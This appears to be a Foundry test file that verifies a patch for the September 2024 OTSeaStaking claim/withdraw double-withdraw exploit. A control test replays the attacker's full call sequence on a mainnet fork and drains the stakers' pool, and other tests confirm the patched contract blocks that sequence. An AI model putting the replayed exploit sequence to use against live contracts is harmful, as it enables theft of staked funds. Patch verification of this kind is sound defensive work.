// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.10;

import "forge-std/Test.sol";

// Patch verification for the OTSeaStaking (Sep 2024) claim()/withdraw() double-withdraw.
//
// The fix (patch/fix.diff): _claimMultiple() reverts with NotAvailable() when a deposit's
// rewardReferenceEpoch is 0 (already withdrawn), the same tombstone check
// _withdrawMultiple() makes. claim() can no longer re-arm a withdrawn deposit.
// The patched runtime in patch/runtime/<address>.hex is the patched source (patch/src/...)
// compiled with the on-chain contract's exact compiler settings, immutables carried over;
// it is built by crypto-training's scripts/build-poc-patch.mjs and is the same code the
// EVM Playground runs in "Patched" mode.
//
// Run offline: _shared/run_poc.sh 2024-09-OTSeaStaking_exp --match-path test/OTSeaStaking_patch.sol -vv

interface IOTSeaStaking {
    struct Deposit {
        uint32 rewardReferenceEpoch;
        uint88 amount;
    }

    function withdraw(uint256[] calldata _indexes, address _receiver) external;
    function claim(uint256[] calldata _indexes, address _receiver) external;
    function getTotalDeposits(address _account) external view returns (uint256);
    function getDeposit(address _account, uint256 _index) external view returns (Deposit memory);
}

interface IRevenueDistributor {
    function distribute() external;
}

interface IERC20Min {
    function balanceOf(address) external view returns (uint256);
    function approve(address, uint256) external returns (bool);
}

interface IRouter {
    function WETH() external pure returns (address);
    function swapExactTokensForETHSupportingFeeOnTransferTokens(
        uint256 amountIn,
        uint256 amountOutMin,
        address[] calldata path,
        address to,
        uint256 deadline
    ) external;
}

contract OTSeaStakingPatchTest is Test {
    uint256 constant FORK_BLOCK = 20_738_191 - 1; // same block as test/OTSeaStaking_exp.sol
    IRevenueDistributor constant DIST = IRevenueDistributor(0x34BCcF4aF03870265Fe99cEc262524F343Cca7ff);
    address constant ATTACKER = 0x5AeC8469414332d62Bf5058fb91F2f8457e5C5CB; // pranked staking position
    IERC20Min constant OTSEA = IERC20Min(0x5dA151B95657e788076D04d56234Bd93e409CB09);
    IRouter constant ROUTER = IRouter(0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D);
    IOTSeaStaking constant STAKING = IOTSeaStaking(0xF2c8e860ca12Cde3F3195423eCf54427A4f30916);
    string constant PATCHED_RUNTIME = "patch/runtime/0xf2c8e860ca12cde3f3195423ecf54427a4f30916.hex";
    bytes4 constant NOT_AVAILABLE = bytes4(keccak256("NotAvailable()")); // OTSeaErrors.NotAvailable()

    function setUp() public {
        vm.createSelectFork("http://127.0.0.1:8545", FORK_BLOCK);
        vm.label(address(DIST), "OTSeaRevenueDistributor");
        vm.label(ATTACKER, "Attacker");
        vm.label(address(OTSEA), "OTSea");
        vm.label(address(ROUTER), "Uniswap V2: Router 2");
        vm.label(address(STAKING), "OTSeaStaking");
    }

    function _applyPatch() internal {
        vm.etch(address(STAKING), vm.parseBytes(vm.trim(vm.readFile(PATCHED_RUNTIME))));
    }

    /// The claim/withdraw index lists of test/OTSeaStaking_exp.sol, in order (46 pairs).
    function _batches() internal pure returns (uint256[][] memory b) {
        b = new uint256[][](46);
        uint256 k;
        for (uint256 i = 0; i < 14; i++) {
            uint256[] memory idx = new uint256[](21);
            for (uint256 j = 0; j < 20; j++) idx[j] = j;
            idx[20] = 20 + i;
            b[k++] = idx;
        }
        for (uint256 i = 0; i < 10; i++) {
            uint256[] memory idx = new uint256[](2);
            idx[0] = 0;
            idx[1] = 34 + i;
            b[k++] = idx;
        }
        for (uint256 i = 0; i < 22; i++) {
            uint256[] memory idx = new uint256[](25);
            for (uint256 j = 0; j < 23; j++) idx[j] = j + 20;
            idx[23] = 70;
            idx[24] = 43 + i;
            b[k++] = idx;
        }
    }

    /// Principal of the attacker's deposits that are still live (not yet withdrawn) at the fork block.
    function _liveStake(address account) internal view returns (uint256 live, uint256 dead) {
        uint256 n = STAKING.getTotalDeposits(account);
        for (uint256 i; i < n; i++) {
            IOTSeaStaking.Deposit memory d = STAKING.getDeposit(account, i);
            if (d.rewardReferenceEpoch != 0) live += d.amount;
            else dead += d.amount;
        }
    }

    function _sell() internal {
        address[] memory path = new address[](2);
        path[0] = address(OTSEA);
        path[1] = ROUTER.WETH();
        OTSEA.approve(address(ROUTER), 6_000_000 ether);
        ROUTER.swapExactTokensForETHSupportingFeeOnTransferTokens(6_000_000 ether, 0, path, ATTACKER, 1_726_188_611);
    }

    /// Control: the original contract is drained by the PoC's own call sequence.
    function test_vulnerable_drainsStakers() public {
        uint256 stakingBefore = OTSEA.balanceOf(address(STAKING));
        (uint256 live,) = _liveStake(ATTACKER);
        DIST.distribute();
        uint256[][] memory b = _batches();
        vm.startPrank(ATTACKER);
        for (uint256 i; i < b.length; i++) {
            STAKING.claim(b[i], ATTACKER);
            STAKING.withdraw(b[i], ATTACKER);
        }
        _sell();
        vm.stopPrank();
        uint256 drained = stakingBefore - OTSEA.balanceOf(address(STAKING));
        emit log_named_decimal_uint("vulnerable: attacker live stake at fork", live, 18);
        emit log_named_decimal_uint("vulnerable: OTSeaStaking lost", drained, 18);
        emit log_named_decimal_uint("vulnerable: attacker OTSea after selling 6M", OTSEA.balanceOf(ATTACKER), 18);
        assertGt(drained, 43_000_000 ether, "stakers' pool drained");
        assertGt(OTSEA.balanceOf(ATTACKER), 37_000_000 ether, "attacker keeps ~37.9M OTSea");
    }

    /// Same calls against the patched contract: the first re-arming claim() reverts with
    /// NotAvailable(), and the attacker can only withdraw its own live stake, once.
    function test_patched_exploitBlocked() public {
        _applyPatch();
        uint256 stakingBefore = OTSEA.balanceOf(address(STAKING));
        uint256 attackerBefore = OTSEA.balanceOf(ATTACKER);
        (uint256 live, uint256 dead) = _liveStake(ATTACKER);
        DIST.distribute();
        uint256[][] memory b = _batches();

        vm.startPrank(ATTACKER);
        // The PoC's very first call: deposits 0-19 were already withdrawn before the attack.
        vm.expectRevert(NOT_AVAILABLE);
        STAKING.claim(b[0], ATTACKER);
        vm.expectRevert(NOT_AVAILABLE);
        STAKING.withdraw(b[0], ATTACKER);

        // The rest of the script, each call on its own (as the Playground replays it):
        // a reverting call does not stop the next one.
        uint256 ok;
        for (uint256 i = 1; i < b.length; i++) {
            try STAKING.claim(b[i], ATTACKER) { ok++; } catch (bytes memory err) {
                assertEq(bytes4(err), NOT_AVAILABLE, "claim refuses a withdrawn deposit");
            }
            try STAKING.withdraw(b[i], ATTACKER) { ok++; } catch (bytes memory err) {
                assertEq(bytes4(err), NOT_AVAILABLE, "withdraw refuses a withdrawn deposit");
            }
        }
        vm.stopPrank();
        vm.expectRevert(); // the attacker no longer holds 6M OTSea to sell
        this.sellAsAttacker();

        uint256 lost = stakingBefore - OTSEA.balanceOf(address(STAKING));
        uint256 gained = OTSEA.balanceOf(ATTACKER) - attackerBefore;
        emit log_named_decimal_uint("patched: attacker live stake at fork", live, 18);
        emit log_named_decimal_uint("patched: attacker's already-withdrawn deposits", dead, 18);
        emit log_named_decimal_uint("patched: OTSeaStaking lost", lost, 18);
        emit log_named_decimal_uint("patched: attacker OTSea gained", gained, 18);
        emit log_named_uint("patched: calls that succeeded (of 92)", ok);
        assertLe(lost, live, "only the attacker's own live stake may leave");
        assertEq(gained, lost, "nothing else is paid out");
        assertGt(OTSEA.balanceOf(address(STAKING)), 43_900_000 ether, "the other stakers keep their OTSea");
    }

    function sellAsAttacker() external {
        vm.startPrank(ATTACKER);
        _sell();
        vm.stopPrank();
    }

    /// Honest staker flow on the patched contract: claim pays ETH on a live deposit, withdraw pays
    /// the principal once, and the withdrawn deposit can be neither claimed nor withdrawn again.
    function test_patched_claimWithdrawStillWork() public {
        _applyPatch();
        DIST.distribute(); // closes an epoch with rewards
        uint256[] memory idx = new uint256[](1);
        idx[0] = 70; // a live deposit of 2,408.77 OTSea
        IOTSeaStaking.Deposit memory d = STAKING.getDeposit(ATTACKER, 70);
        assertGt(d.rewardReferenceEpoch, 0, "deposit 70 is live");

        address user = makeAddr("receiver");
        vm.startPrank(ATTACKER);
        STAKING.claim(idx, user);
        assertGt(user.balance, 0, "claim pays ETH rewards");
        uint256 before = OTSEA.balanceOf(user);
        STAKING.withdraw(idx, user);
        assertEq(OTSEA.balanceOf(user) - before, d.amount, "withdraw pays the principal once");

        vm.expectRevert(NOT_AVAILABLE);
        STAKING.claim(idx, user);
        vm.expectRevert(NOT_AVAILABLE);
        STAKING.withdraw(idx, user);
        vm.stopPrank();
        assertEq(STAKING.getDeposit(ATTACKER, 70).rewardReferenceEpoch, 0, "stays withdrawn");
    }
}
